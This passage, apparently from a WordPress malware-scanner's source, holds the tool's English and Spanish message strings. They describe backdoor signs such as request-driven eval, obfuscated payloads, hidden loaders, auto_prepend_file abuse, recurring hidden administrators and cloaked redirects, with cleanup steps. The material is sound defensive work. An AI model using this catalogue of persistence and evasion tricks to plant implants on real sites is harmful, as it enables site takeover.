      'index-in-uploads': ['index.php inside uploads', 'Some plugins drop an empty index.php ("Silence is golden") to stop folder listing. That is harmless; a long or scrambled one is not.', 'Open it: it should be a few lines with no code.'],
      'hidden-php': ['Hidden PHP files (name starts with a dot)', 'A dot hides a file from most file managers and from a quick ls. Sucuri found the SC backdoor (30 Sep 2026) living in hidden loaders like wp-content/.c1b12371.php.', 'Treat as malicious unless you know exactly what put it there. Check .user.ini and .htaccess for auto_prepend_file pointing at it before you delete it (see the cleanup order).'],
      'hex-zip': ['ZIP files with random hexadecimal names in wp-content', 'The SC infection keeps a "restore bundle" ZIP with a random hex name in wp-content, uploads or a theme folder, to rebuild itself after a cleanup (Sucuri, 30 Sep 2026).', 'Remove it in the same pass as the rest of the files.'],
      'ini-present': ['PHP settings files in the site (.user.ini / php.ini)', 'These can set auto_prepend_file, which runs a PHP file before every request, even ones that never reach WordPress. Wordfence uses this legitimately; malware too.', 'Paste their contents here: Polizón tells you if the prepend points at something odd.'],
      'dropin': ['Drop-in: {file}', '', ''],
      'dropin.cache': 'Loaded before ordinary plugins when WP_CACHE is on. A cache plugin (WP Rocket, W3 Total Cache, WP Super Cache, LiteSpeed...) puts it there. Sucuri calls this "the earliest and most dangerous position" for malware.',
      'dropin.db': 'Loaded on every request, very early. Query Monitor, W3 Total Cache and some database plugins use it. The SC backdoor hid its whole payload here.',
      'dropin.ocache': 'An external object cache (Redis, Memcached). Usually added by a cache plugin or by the host.',
      'dropin.msg': 'Shown only on errors or maintenance. Small files are normal.',
      'dropin.install': 'Runs during installation only. Rare on a live site.',
      'dropin.multisite': 'Runs before Multisite loads (domain mapping). Only on Multisite.',
      'dropin.fix': 'Make sure a plugin or your host you know put it there (its first lines usually name it). If no active plugin claims it, or it has scrambled code, it is not yours.',
      'loose-wpcontent-php': ['Loose PHP files directly in wp-content', 'WordPress only expects index.php and the drop-ins here. In the SC case the visible "shim" (wp-content/c1b12371.php) just included a hidden file next to it.', 'Open each one. If it only includes another file, follow that file too.'],
      'core-lookalike': ['PHP files at the root that imitate WordPress core', 'They start with "wp-" but are not part of WordPress. Sucuri found wp-user.php at the root recreating an administrator every time it was deleted (23 Sep 2025).', 'Compare with the official list (index.php, wp-login.php, wp-cron.php, xmlrpc.php and the other wp-*.php files). Remove anything else after reading it; run "wp core verify-checksums" to confirm.'],
      'root-php': ['Other PHP files at the root', 'Not part of WordPress. Could be a host tool, an old installer, a test file someone forgot... or a backdoor.', 'Find out who put each one there. If nobody knows, move it out of the site.'],
      'root-known': ['{file} at the root ({vendor})', 'Expected when {vendor} firewall runs in "extended protection" mode.', ''],
      'twin-plugin': ['The same plugin in mu-plugins and in plugins', 'A copy in each place is the SC trick: each copy rewrites the other, and mu-plugins do not show in the normal plugin list (Sucuri, 30 Sep 2026).', 'Delete both copies at the same time, after the steps above it in the cleanup order.'],
      'mu-list': ['{n} must-use plugin(s) — they run always and cannot be switched off', 'They do not appear in the normal Plugins screen, only under "Must-Use". Hosts add their own (for example for caching or login), which is fine.', 'You should recognise every one. Ask your host about any you do not.'],
      'ioc-plugin': ['Plugin folder "{name}" matches a published infection', 'Name listed as an indicator of compromise by {src}.', 'Treat the site as compromised: follow the cleanup order.'],
      newest: ['The {n} most recently changed PHP files', 'Attackers change files; a cluster of PHP changes on a day you did not update anything is a lead.', ''],
      'no-root': ['Could not find the WordPress root in the file list', 'No path contains wp-content/, wp-includes/ or wp-admin/, so root-level checks were skipped.', 'List from the folder that holds wp-config.php, for example: find . -type f'],
      'php-exec-input': ['Runs code or commands taken from the web request', 'eval/system/include and similar receive data from $_GET, $_POST, $_COOKIE or $_REQUEST: whoever knows the trick can run anything on your server. Line {line}.', 'This is a backdoor unless you wrote it. Remove the whole block (or file) and follow the cleanup order.'],
      'php-var-func': ['Calls a function whose name comes from the request', 'A pattern like $f($_POST[...]) lets the visitor choose which PHP function runs. Line {line}.', 'Remove it: no plugin you need works this way.'],
      'php-obfuscated-eval': ['Decodes hidden code and runs it', 'eval() of base64/gzinflate/str_rot13 output: the classic way to hide a backdoor. Line {line}.', 'Remove the whole injected block. If it is in a plugin or theme file, reinstall that plugin or theme from a fresh official copy.'],
      'php-preg-e': ['preg_replace with the /e modifier', 'Runs the replacement as PHP code. Removed from PHP in version 7.0; still used by old backdoors. Line {line}.', 'Remove it.'],
      'php-hidden-include': ['Includes a hidden (dot-named) PHP file', 'That is exactly the SC "shim": a plain file whose only job is to load a hidden one. Line {line}.', 'Open the hidden file it loads; follow the cleanup order.'],
      'php-wporg-email': ['Uses an @wordpress.org email address', 'WordPress.org does not create accounts on your site. Sucuri\'s fake "wp-compat" plugin created the administrator adminbackup@wordpress.org (29 Jul 2025). Line {line}.', 'Find the account in Users and the code that creates it; remove both in the same pass.'],
      'php-default-role': ['Sets the default role for new users to administrator', 'Anyone who registers becomes an administrator. A known trick after a break-in. Line {line}.', 'Remove the code; in Settings > General set "New User Default Role" back to Subscriber and untick "Anyone can register" unless you need it.'],
      'php-auth-cookie': ['Logs someone in as a fixed user ID', 'wp_set_auth_cookie() with a number logs the visitor in as that user without a password. Line {line}.', 'Remove it unless you wrote it for a test.'],
      'php-kills-security': ['Deactivates or deletes a security plugin', 'The SC backdoor receives lists of security plugins to deactivate and delete (Sucuri, 30 Sep 2026).', 'Remove the code; reinstall your security plugin after the cleanup.'],
      'php-eval': ['Uses eval()', 'eval runs a string as code. Rare in honest themes and plugins. Line {line}.', 'Read what it evaluates. If you cannot tell, ask the plugin or theme author.'],
      'php-long-blob': ['Long encoded text inside the code', 'Hundreds of base64 or \\x characters in a row usually hide something. Line {line}.', 'Compare the file with a fresh copy of the same plugin or theme version.'],
      'php-writes-php': ['Writes PHP files or clears the PHP cache', 'Writing .php files or calling opcache_invalidate is how SC rebuilt its loaders right after a cleanup. Line {line}.', 'Read what it writes and where.'],
      'php-js-obf': ['Scrambled JavaScript inside PHP', 'Long String.fromCharCode lists or atob() of long text are used to hide injected scripts (redirects, card skimmers). Line {line}.', 'Find where it is printed (wp_head / wp_footer) and remove it.'],
      'php-users-can-register': ['Turns on "Anyone can register"', 'Combined with a changed default role it gives strangers an account. Line {line}.', 'Remove it unless your site really takes sign-ups.'],
      'php-creates-admin': ['Code that creates or promotes an administrator', '', 'Find the account it creates in Users (also with "wp user list --role=administrator") and remove the account and the code in the same pass.'],
      'php-creates-admin.creds': 'It carries a fixed user name and password: the account comes back every time you delete it. Line {line}.',
      'php-creates-admin.hides': 'It also hides users from the Users screen. That is the pattern of the fake "wp-compat" plugin (Sucuri, 29 Jul 2025). Line {line}.',
      'php-creates-admin.theme': 'A theme\'s functions.php has no reason to create administrators. Sucuri traced a returning admin to an add_action appended there. Line {line}.',
      'php-creates-admin.plain': 'Some membership and setup plugins do this honestly. Check that it is one of yours. Line {line}.',
      'php-hides-users': ['Changes the Users screen or user counts', 'Hooks like pre_user_query or views_users can hide an account from you. Line {line}.', 'Read what it filters out. Compare the count in Users with "wp user list".'],
      'php-hides-plugins': ['Changes the list of plugins you see', 'all_plugins / show_advanced_plugins can hide a plugin (or the Must-Use list) from the dashboard. White-label tools do it too. Line {line}.', 'Compare the dashboard list with the folders in wp-content/plugins and wp-content/mu-plugins.'],
      'php-cloak-redirect': ['A redirect that only some visitors get', 'It checks who the visitor is (browser, phone, came from Google, has a cookie) and sends them to an outside address, often hidden. Sucuri documented one in functions.php that skipped logged-in users and bots so the owner never saw it (23 Jan 2025). Line {line}.', 'Remove the block. Test in a private window from a phone, and from a Google search result.'],
      'php-cond-redirect': ['Redirect to an outside address under a condition', 'Many sites do this honestly (login pages, language). Line {line}.', 'Check that the address is yours or a partner you know.'],
      'php-remote-eval': ['Downloads something and runs code', 'A remote request plus eval in the same file: code fetched from the internet can run on your server.', 'Read where it downloads from. Unless it is a plugin you trust, remove it.'],
      'php-long-line': ['A very long single line of code', 'Over 3000 characters on line {line}: injected code is often packed into one line, at the very top or bottom.', 'Look at the start and end of the file.'],
      'php-clean': ['Nothing suspicious in this PHP', 'None of the backdoor patterns matched. Clever malware can still look normal (SC had no eval and no readable function names).', ''],
      'core-old': ['WordPress {ver}: update to 7.1.5', '7.1.4 (28 Oct 2026) fixed a weakness in the upgrade process that could run code; on 3 Nov 2026 CISA listed a WordPress core race condition, CVE-2026-119977, as exploited; 7.1.5 (18 Nov 2026) fixed more security issues.', 'Update after the cleanup, and before you open the site again.'],
      'core-branch': ['WordPress {ver} is on an older branch', 'Security fixes go to older branches for a while; check that your branch received the November 2026 security releases.', 'Plan the move to 7.1.x.'],
      'core-ok': ['WordPress {ver}', 'On the current branch.', ''],
      'prepend': ['auto_{which}_file runs {target} before every PHP request', 'This line makes PHP run that file before (or after) anything else, even for requests that never reach WordPress. The SC infection used it to load a hidden file (Sucuri, 30 Sep 2026). Line {line}.', 'If it is not a firewall you installed: first empty the target file (leave "<?php" only), then remove this line, wait 5 minutes, and only then delete the file. PHP caches this setting for up to 300 seconds; deleting the file first breaks every page.'],
      'prepend-known': ['auto_prepend_file loads {vendor}', 'Expected when the {vendor} firewall is in "extended protection" mode ({target}).', 'Fine if {vendor} is installed. If you removed {vendor}, remove this line too.'],
      'ini-clean': ['No auto_prepend_file here', '', ''],
      'ht-referer-redirect': ['Visitors who come from a search engine are sent to {host}', 'A rule that fires only when the visitor arrives from Google, Bing and similar: the owner, who types the address, never sees it. Line {line}.', 'Remove the RewriteCond lines and this RewriteRule. Then look for the code that wrote them (it often rewrites .htaccess again).'],
      'ht-mobile-redirect': ['Phones are sent to {host}', 'A rule that fires only for mobile browsers. Owners on a computer never see it (see Google\'s note on sneaky mobile redirects). Line {line}.', 'Remove it unless {host} is your own mobile site.'],
      'ht-handler': ['Image or text files run as PHP', 'AddHandler/SetHandler makes Apache run files like .jpg or .txt as PHP, so a "picture" can be a backdoor.', 'Remove the line and look for the file it was meant for.'],
      'ht-errordoc': ['Error pages sent to an outside address', 'ErrorDocument pointing to another site sends lost visitors (and search engines) away.', 'Use a local page (/404.html) unless that address is yours.'],
      'ht-external-rule': ['Rewrite rules that send visitors to: {hosts}', 'Redirects to other domains. Fine for old domains you own; a sign of a hack when you do not know the address.', 'Check each address is yours.'],
      'ht-wp-block': ['Standard "BEGIN WordPress" block', 'It matches what WordPress writes.', ''],
      'ht-wp-block-changed': ['The "BEGIN WordPress" block has extra or changed rules', 'WordPress writes a short fixed block here; anything else between the markers was added by someone.', 'Compare with Settings > Permalinks: saving that screen rewrites the block.'],
      'ht-clean': ['Nothing suspicious in this .htaccess', '', ''],
      'user-wporg': ['Administrator-looking account with an @wordpress.org email: {login}', 'WordPress.org never creates accounts on your site; adminbackup@wordpress.org was the account made by the fake "wp-compat" plugin (Sucuri, 29 Jul 2025).', 'Do not just delete it: first find and remove the code that recreates it, then delete the account and give its posts to a real user.'],
      'user-ioc': ['User "{login}" matches a published infection', 'Name listed as an indicator of compromise by {src}.', 'Follow the cleanup order.'],
      admins: ['{n} administrator(s), newest first', 'Every administrator can install code. Keep only the people who need it.', 'Downgrade the rest to Editor. Also compare this count with the Users screen: a difference means something is hiding accounts.'],
      'admin-recent': ['{n} administrator(s) created in the last 60 days', 'Did you create them?', 'If not, the site is compromised: follow the cleanup order before deleting them.'],
      'users-noroles': ['The user list has no roles column', 'Run: wp user list --fields=ID,user_login,user_email,user_registered,roles --format=csv', ''],
      'users-unread': ['Could not read the user list', 'Paste the output of wp user list (table, csv or json).', ''],
      'unknown-input': ['Did not recognise this text', 'Paste a file list, .htaccess, .user.ini, PHP code or the output of wp user list. Several files at once: head -n 100000 .htaccess .user.ini wp-content/themes/*/functions.php', ''],
      'c.backup': 'Copy the whole site and database somewhere offline first (evidence, and a way back). Take the site down for maintenance if you can.',
      'c.prepend': 'Neutralise auto_prepend_file before deleting its target: empty the target (leave "<?php"), remove the directive from .user.ini, php.ini and .htaccess, wait 5 minutes (PHP caches it for up to 300 s).',
      'c.offdisk': 'Clear the copies that live outside files: suspicious rows in wp_options, malicious cron events (wp cron event list) and any database trigger (information_schema.TRIGGERS). If any survives, the files come back.',
      'c.admin': 'Remove the hidden administrators (and the option that points at them, like _pre_user_id).',
      'c.files': 'Delete all the bad files in one pass: hidden loaders, the shim, both copies of a twin plugin, the ZIP bundle, bad drop-ins, the injected block in functions.php. Reinstall core, plugins and themes from fresh official copies.',
      'c.close': 'Close the door they came in through: update WordPress, every plugin and theme; delete what you do not use.',
      'c.secrets': 'Then change every password (WordPress users, hosting, FTP/SFTP, database) and the keys and salts in wp-config.php. Change them again if you already did it before cleaning.',
      'c.watch': 'If a file comes back, a copy still lives somewhere else (database, cron, another file). Go back to step 3 instead of deleting the same file again.',
      'n.verify': 'wp core verify-checksums  — compares WordPress core files with WordPress.org (add --include-root to also report extra files at the root)',
      'n.plugins': 'wp plugin verify-checksums --all  — the same for plugins from wordpress.org',
      'n.admins': 'wp user list --role=administrator --fields=ID,user_login,user_email,user_registered --format=csv  — paste it here',
      'n.caps': 'SELECT user_id, meta_key FROM <prefix>usermeta WHERE meta_key LIKE \'%capabilities\';  — a meta_key whose prefix is not your table prefix is a hidden account (Sucuri, SC)',
      'n.triggers': 'SELECT TRIGGER_NAME, EVENT_OBJECT_TABLE FROM information_schema.TRIGGERS WHERE TRIGGER_SCHEMA = DATABASE();  — a trigger that recreates an administrator survived even a full file restore in the SC case (Sucuri)',
      'n.cron': 'wp cron event list  — look for hooks no plugin of yours explains',
      'n.files': 'find . -type f -name "*.php" -newermt "2026-11-01" -printf "%TY-%Tm-%Td %TH:%TM %p\\n"  — paste it here to see the newest PHP files'
    },
    es: {
      'v.fix': 'Hay señales de un intruso. Limpia en el orden de abajo, todo de una vez.',
      'v.check': 'Nada concluyente, pero hay cosas que debe mirar una persona.',
      'v.ok': 'Nada sospechoso en lo que pegaste. Eso no prueba que el sitio esté limpio: pega más (lista de archivos, .htaccess, functions.php, lista de usuarios).',
      'v.empty': 'Pega una lista de archivos, un archivo de configuración, código PHP o la lista de usuarios.',
      'lv.fix': 'ARREGLAR', 'lv.check': 'REVISAR', 'lv.ok': 'BIEN', 'lv.info': 'DATO',
      'k.files': 'lista de archivos', 'k.php': 'código PHP', 'k.htaccess': '.htaccess', 'k.ini': 'ajustes de PHP', 'k.users': 'lista de usuarios', 'k.unknown': 'no reconocido', 'k.empty': 'vacío',
      read: 'Leído', cleanup: 'Orden de limpieza (de una sola vez, o se reconstruye)', next: 'Siguientes comprobaciones (solo lectura)', fixlabel: 'Qué hacer',
      'php-in-uploads': ['Archivos PHP dentro de la carpeta uploads', 'WordPress guarda en wp-content/uploads imágenes y documentos, no código. Un PHP ahí es el lugar clásico de una web shell (un archivo que el atacante abre en el navegador para ejecutar órdenes).', 'Ábrelos con un editor de texto (no los visites en el navegador). Salvo que los haya creado un plugin de confianza, sácalos del sitio y guarda una copia fuera de línea como evidencia.'],
      'index-in-uploads': ['index.php dentro de uploads', 'Algunos plugins dejan un index.php vacío («Silence is golden») para impedir que se liste la carpeta. Eso es inofensivo; uno largo o revuelto no lo es.', 'Ábrelo: deberían ser pocas líneas sin código.'],
      'hidden-php': ['Archivos PHP ocultos (el nombre empieza con punto)', 'El punto oculta el archivo en la mayoría de los gestores y en un ls rápido. Sucuri encontró la puerta trasera SC (30-09-2026) viviendo en cargadores ocultos como wp-content/.c1b12371.php.', 'Trátalo como malicioso salvo que sepas exactamente qué lo creó. Antes de borrarlo, revisa si .user.ini o .htaccess tienen un auto_prepend_file que apunte a él (ver el orden de limpieza).'],
      'hex-zip': ['ZIP con nombres hexadecimales al azar en wp-content', 'La infección SC guarda un ZIP de «restauración» con nombre hexadecimal en wp-content, uploads o una carpeta del tema para reconstruirse después de una limpieza (Sucuri, 30-09-2026).', 'Bórralo en la misma pasada que el resto de los archivos.'],
      'ini-present': ['Archivos de ajustes de PHP en el sitio (.user.ini / php.ini)', 'Pueden fijar auto_prepend_file, que ejecuta un PHP antes de cada petición, incluso las que nunca llegan a WordPress. Wordfence lo usa de forma legítima; el malware también.', 'Pega su contenido aquí: Polizón te dice si el prepend apunta a algo raro.'],
      'dropin': ['Drop-in: {file}', '', ''],
      'dropin.cache': 'Se carga antes que los plugins normales cuando WP_CACHE está activo. Lo pone un plugin de caché (WP Rocket, W3 Total Cache, WP Super Cache, LiteSpeed...). Sucuri lo llama «la posición más temprana y peligrosa» para el malware.',
      'dropin.db': 'Se carga en cada petición, muy pronto. Lo usan Query Monitor, W3 Total Cache y algunos plugins de base de datos. La puerta trasera SC escondió aquí su carga completa.',
      'dropin.ocache': 'Una caché de objetos externa (Redis, Memcached). Suele ponerla un plugin de caché o el hosting.',
      'dropin.msg': 'Solo se muestra en errores o en mantenimiento. Archivos pequeños son normales.',
      'dropin.install': 'Solo corre durante la instalación. Raro en un sitio en producción.',
      'dropin.multisite': 'Corre antes de cargar Multisite (mapeo de dominios). Solo en Multisite.',
      'dropin.fix': 'Comprueba que lo puso un plugin o tu hosting conocido (sus primeras líneas suelen decirlo). Si ningún plugin activo lo reclama, o tiene código revuelto, no es tuyo.',
      'loose-wpcontent-php': ['Archivos PHP sueltos directamente en wp-content', 'WordPress solo espera aquí index.php y los drop-ins. En el caso SC, el «shim» visible (wp-content/c1b12371.php) solo incluía un archivo oculto a su lado.', 'Abre cada uno. Si solo incluye otro archivo, sigue también ese.'],
      'core-lookalike': ['Archivos PHP en la raíz que imitan al núcleo de WordPress', 'Empiezan con «wp-» pero no son parte de WordPress. Sucuri encontró wp-user.php en la raíz recreando un administrador cada vez que lo borraban (23-09-2025).', 'Compara con la lista oficial (index.php, wp-login.php, wp-cron.php, xmlrpc.php y los otros wp-*.php). Lo demás se retira después de leerlo; confirma con «wp core verify-checksums».'],
      'root-php': ['Otros archivos PHP en la raíz', 'No son de WordPress. Puede ser una herramienta del hosting, un instalador viejo, una prueba olvidada... o una puerta trasera.', 'Averigua quién puso cada uno. Si nadie sabe, sácalo del sitio.'],
      'root-known': ['{file} en la raíz ({vendor})', 'Esperable cuando el cortafuegos de {vendor} funciona en modo «extended protection».', ''],
      'twin-plugin': ['El mismo plugin en mu-plugins y en plugins', 'Una copia en cada lugar es el truco de SC: cada copia reescribe a la otra, y los mu-plugins no salen en la lista normal de plugins (Sucuri, 30-09-2026).', 'Borra las dos copias a la vez, después de los pasos anteriores del orden de limpieza.'],
      'mu-list': ['{n} plugin(s) obligatorios (mu-plugins): corren siempre y no se pueden desactivar', 'No aparecen en la pantalla normal de Plugins, solo en «Must-Use». Los hostings agregan los suyos (por ejemplo para caché o acceso), y eso está bien.', 'Debes reconocer cada uno. Pregúntale al hosting por los que no conozcas.'],
      'ioc-plugin': ['La carpeta de plugin «{name}» coincide con una infección publicada', 'Nombre publicado como indicador de compromiso por {src}.', 'Trata el sitio como comprometido: sigue el orden de limpieza.'],
      newest: ['Los {n} archivos PHP cambiados más recientemente', 'Los atacantes cambian archivos; varios PHP cambiados un día en que no actualizaste nada es una pista.', ''],
      'no-root': ['No encontré la raíz de WordPress en la lista', 'Ninguna ruta contiene wp-content/, wp-includes/ ni wp-admin/, así que se omitieron las revisiones de la raíz.', 'Lista desde la carpeta que tiene wp-config.php, por ejemplo: find . -type f'],
      'php-exec-input': ['Ejecuta código u órdenes que vienen en la petición web', 'eval/system/include y similares reciben datos de $_GET, $_POST, $_COOKIE o $_REQUEST: quien conozca el truco puede ejecutar lo que quiera en tu servidor. Línea {line}.', 'Es una puerta trasera salvo que la hayas escrito tú. Quita el bloque (o el archivo) completo y sigue el orden de limpieza.'],
      'php-var-func': ['Llama a una función cuyo nombre viene en la petición', 'Un patrón como $f($_POST[...]) deja que el visitante elija qué función de PHP se ejecuta. Línea {line}.', 'Quítalo: ningún plugin que necesites funciona así.'],
      'php-obfuscated-eval': ['Decodifica código oculto y lo ejecuta', 'eval() del resultado de base64/gzinflate/str_rot13: la forma clásica de esconder una puerta trasera. Línea {line}.', 'Quita todo el bloque inyectado. Si está en un archivo de plugin o tema, reinstálalo desde una copia oficial nueva.'],
      'php-preg-e': ['preg_replace con el modificador /e', 'Ejecuta el reemplazo como código PHP. PHP lo eliminó en la versión 7.0; las puertas traseras viejas lo siguen usando. Línea {line}.', 'Quítalo.'],
      'php-hidden-include': ['Incluye un archivo PHP oculto (con punto)', 'Es justo el «shim» de SC: un archivo normal cuya única tarea es cargar uno oculto. Línea {line}.', 'Abre el archivo oculto que carga y sigue el orden de limpieza.'],
      'php-wporg-email': ['Usa un correo @wordpress.org', 'WordPress.org no crea cuentas en tu sitio. El plugin falso «wp-compat» de Sucuri creó el administrador adminbackup@wordpress.org (29-07-2025). Línea {line}.', 'Busca la cuenta en Usuarios y el código que la crea; quita ambos en la misma pasada.'],
      'php-default-role': ['Cambia el rol por defecto de los usuarios nuevos a administrador', 'Cualquiera que se registre queda como administrador. Un truco conocido después de una intrusión. Línea {line}.', 'Quita el código; en Ajustes > Generales vuelve «Perfil predeterminado para nuevos usuarios» a Suscriptor y desmarca «Cualquiera puede registrarse» si no lo necesitas.'],
      'php-auth-cookie': ['Inicia sesión como un usuario fijo', 'wp_set_auth_cookie() con un número deja al visitante conectado como ese usuario sin contraseña. Línea {line}.', 'Quítalo, salvo que lo hayas escrito tú para una prueba.'],
      'php-kills-security': ['Desactiva o borra un plugin de seguridad', 'La puerta trasera SC recibe listas de plugins de seguridad para desactivar y borrar (Sucuri, 30-09-2026).', 'Quita el código; reinstala tu plugin de seguridad después de limpiar.'],
      'php-eval': ['Usa eval()', 'eval ejecuta un texto como código. Es raro en temas y plugins honestos. Línea {line}.', 'Lee qué evalúa. Si no lo entiendes, pregúntale al autor del plugin o tema.'],
      'php-long-blob': ['Texto codificado largo dentro del código', 'Cientos de caracteres base64 o \\x seguidos suelen esconder algo. Línea {line}.', 'Compara el archivo con una copia nueva de la misma versión del plugin o tema.'],
      'php-writes-php': ['Escribe archivos PHP o limpia la caché de PHP', 'Escribir archivos .php o llamar a opcache_invalidate es como SC reconstruía sus cargadores justo después de una limpieza. Línea {line}.', 'Lee qué escribe y dónde.'],
      'php-js-obf': ['JavaScript revuelto dentro del PHP', 'Las listas largas de String.fromCharCode o atob() de textos largos se usan para esconder scripts inyectados (redirecciones, robo de tarjetas). Línea {line}.', 'Busca dónde se imprime (wp_head / wp_footer) y quítalo.'],
      'php-users-can-register': ['Activa «Cualquiera puede registrarse»', 'Junto con un rol por defecto cambiado le da una cuenta a cualquiera. Línea {line}.', 'Quítalo, salvo que tu sitio de verdad acepte registros.'],
      'php-creates-admin': ['Código que crea o asciende a un administrador', '', 'Busca en Usuarios la cuenta que crea (también con «wp user list --role=administrator») y quita la cuenta y el código en la misma pasada.'],
      'php-creates-admin.creds': 'Lleva un nombre de usuario y una contraseña fijos: la cuenta vuelve cada vez que la borras. Línea {line}.',
      'php-creates-admin.hides': 'Además oculta usuarios en la pantalla Usuarios. Es el patrón del plugin falso «wp-compat» (Sucuri, 29-07-2025). Línea {line}.',
      'php-creates-admin.theme': 'El functions.php de un tema no tiene por qué crear administradores. Sucuri rastreó un administrador que volvía a un add_action agregado ahí. Línea {line}.',
      'php-creates-admin.plain': 'Algunos plugins de membresía o de instalación lo hacen de forma honesta. Comprueba que sea uno tuyo. Línea {line}.',
      'php-hides-users': ['Cambia la pantalla Usuarios o el conteo de usuarios', 'Ganchos como pre_user_query o views_users pueden ocultarte una cuenta. Línea {line}.', 'Lee qué filtra. Compara el conteo de Usuarios con «wp user list».'],
      'php-hides-plugins': ['Cambia la lista de plugins que ves', 'all_plugins / show_advanced_plugins pueden ocultar un plugin (o la lista Must-Use) del escritorio. Las herramientas de marca blanca también lo hacen. Línea {line}.', 'Compara la lista del escritorio con las carpetas de wp-content/plugins y wp-content/mu-plugins.'],
      'php-cloak-redirect': ['Una redirección que solo reciben algunos visitantes', 'Mira quién es el visitante (navegador, teléfono, si viene de Google, si tiene una cookie) y lo manda a una dirección externa, a menudo escondida. Sucuri documentó una en functions.php que se saltaba a los usuarios conectados y a los bots, así que el dueño nunca la veía (23-01-2025). Línea {line}.', 'Quita el bloque. Prueba en una ventana privada desde un teléfono y desde un resultado de Google.'],
      'php-cond-redirect': ['Redirección a una dirección externa bajo una condición', 'Muchos sitios lo hacen de forma honesta (acceso, idioma). Línea {line}.', 'Comprueba que la dirección sea tuya o de un socio que conoces.'],
      'php-remote-eval': ['Descarga algo y ejecuta código', 'Una petición remota más eval en el mismo archivo: código traído de internet puede ejecutarse en tu servidor.', 'Lee de dónde descarga. Salvo que sea un plugin de confianza, quítalo.'],
      'php-long-line': ['Una línea de código larguísima', 'Más de 3000 caracteres en la línea {line}: el código inyectado suele ir apretado en una línea, al principio o al final.', 'Mira el inicio y el final del archivo.'],
      'php-clean': ['Nada sospechoso en este PHP', 'No coincidió ningún patrón de puerta trasera. Un malware hábil puede verse normal (SC no tenía eval ni nombres de funciones legibles).', ''],
      'core-old': ['WordPress {ver}: actualiza a 7.1.5', 'La 7.1.4 (28-10-2026) corrigió una debilidad del proceso de actualización que podía ejecutar código; el 03-11-2026 CISA listó como explotada una condición de carrera del núcleo, CVE-2026-119977; la 7.1.5 (18-11-2026) corrigió más fallos de seguridad.', 'Actualiza después de limpiar y antes de abrir el sitio otra vez.'],
      'core-branch': ['WordPress {ver} está en una rama antigua', 'Las correcciones de seguridad llegan a ramas antiguas durante un tiempo; comprueba que tu rama recibió las versiones de seguridad de noviembre de 2026.', 'Planifica el paso a 7.1.x.'],
      'core-ok': ['WordPress {ver}', 'En la rama actual.', ''],
      'prepend': ['auto_{which}_file ejecuta {target} antes de cada petición PHP', 'Esta línea hace que PHP ejecute ese archivo antes (o después) de todo, incluso en peticiones que nunca llegan a WordPress. La infección SC la usó para cargar un archivo oculto (Sucuri, 30-09-2026). Línea {line}.', 'Si no es un cortafuegos que instalaste tú: primero vacía el archivo de destino (deja solo «<?php»), después quita esta línea, espera 5 minutos y solo entonces borra el archivo. PHP guarda este ajuste en caché hasta 300 segundos; si borras primero el archivo, se caen todas las páginas.'],
      'prepend-known': ['auto_prepend_file carga {vendor}', 'Esperable cuando el cortafuegos de {vendor} está en modo «extended protection» ({target}).', 'Está bien si {vendor} está instalado. Si quitaste {vendor}, quita también esta línea.'],
      'ini-clean': ['Sin auto_prepend_file aquí', '', ''],
      'ht-referer-redirect': ['Quien llega desde un buscador es enviado a {host}', 'Una regla que solo se activa cuando el visitante viene de Google, Bing y similares: el dueño, que escribe la dirección, nunca la ve. Línea {line}.', 'Quita las líneas RewriteCond y esta RewriteRule. Después busca el código que las escribió (suele volver a escribir el .htaccess).'],
      'ht-mobile-redirect': ['Los teléfonos son enviados a {host}', 'Una regla que solo se activa en navegadores móviles. El dueño, en el computador, nunca la ve (ver la nota de Google sobre redirecciones móviles engañosas). Línea {line}.', 'Quítala, salvo que {host} sea tu propio sitio móvil.'],
      'ht-handler': ['Imágenes o textos que se ejecutan como PHP', 'AddHandler/SetHandler hace que Apache ejecute como PHP archivos como .jpg o .txt, así que una «foto» puede ser una puerta trasera.', 'Quita la línea y busca el archivo para el que estaba pensada.'],
      'ht-errordoc': ['Páginas de error enviadas a una dirección externa', 'Un ErrorDocument que apunta a otro sitio manda lejos a los visitantes perdidos (y a los buscadores).', 'Usa una página local (/404.html) salvo que esa dirección sea tuya.'],
      'ht-external-rule': ['Reglas que mandan visitantes a: {hosts}', 'Redirecciones a otros dominios. Bien para dominios antiguos tuyos; señal de intrusión si no conoces la dirección.', 'Comprueba que cada dirección sea tuya.'],
      'ht-wp-block': ['Bloque «BEGIN WordPress» estándar', 'Coincide con lo que escribe WordPress.', ''],
      'ht-wp-block-changed': ['El bloque «BEGIN WordPress» tiene reglas extra o cambiadas', 'WordPress escribe aquí un bloque corto y fijo; cualquier otra cosa entre las marcas la agregó alguien.', 'Compáralo con Ajustes > Enlaces permanentes: al guardar esa pantalla se reescribe el bloque.'],
      'ht-clean': ['Nada sospechoso en este .htaccess', '', ''],
      'user-wporg': ['Cuenta con correo @wordpress.org: {login}', 'WordPress.org nunca crea cuentas en tu sitio; adminbackup@wordpress.org fue la cuenta creada por el plugin falso «wp-compat» (Sucuri, 29-07-2025).', 'No la borres sin más: primero encuentra y quita el código que la recrea, después borra la cuenta y asigna sus entradas a un usuario real.'],
      'user-ioc': ['El usuario «{login}» coincide con una infección publicada', 'Nombre publicado como indicador de compromiso por {src}.', 'Sigue el orden de limpieza.'],
      admins: ['{n} administrador(es), el más nuevo primero', 'Cada administrador puede instalar código. Deja solo a quienes lo necesitan.', 'Baja a los demás a Editor. Compara también este número con la pantalla Usuarios: si no coincide, algo está ocultando cuentas.'],
      'admin-recent': ['{n} administrador(es) creados en los últimos 60 días', '¿Los creaste tú?', 'Si no, el sitio está comprometido: sigue el orden de limpieza antes de borrarlos.'],
      'users-noroles': ['La lista de usuarios no trae la columna de roles', 'Ejecuta: wp user list --fields=ID,user_login,user_email,user_registered,roles --format=csv', ''],
      'users-unread': ['No pude leer la lista de usuarios', 'Pega la salida de wp user list (tabla, csv o json).', ''],
      'unknown-input': ['No reconocí este texto', 'Pega una lista de archivos, .htaccess, .user.ini, código PHP o la salida de wp user list. Varios archivos a la vez: head -n 100000 .htaccess .user.ini wp-content/themes/*/functions.php', ''],
      'c.backup': 'Primero copia todo el sitio y la base de datos fuera de línea (evidencia y vuelta atrás). Pon el sitio en mantenimiento si puedes.',
      'c.prepend': 'Neutraliza auto_prepend_file antes de borrar su destino: vacía el destino (deja «<?php»), quita la directiva de .user.ini, php.ini y .htaccess y espera 5 minutos (PHP la guarda hasta 300 s).',
      'c.offdisk': 'Limpia las copias que viven fuera de los archivos: filas sospechosas en wp_options, eventos cron maliciosos (wp cron event list) y cualquier trigger de la base de datos (information_schema.TRIGGERS). Si alguna sobrevive, los archivos vuelven.',
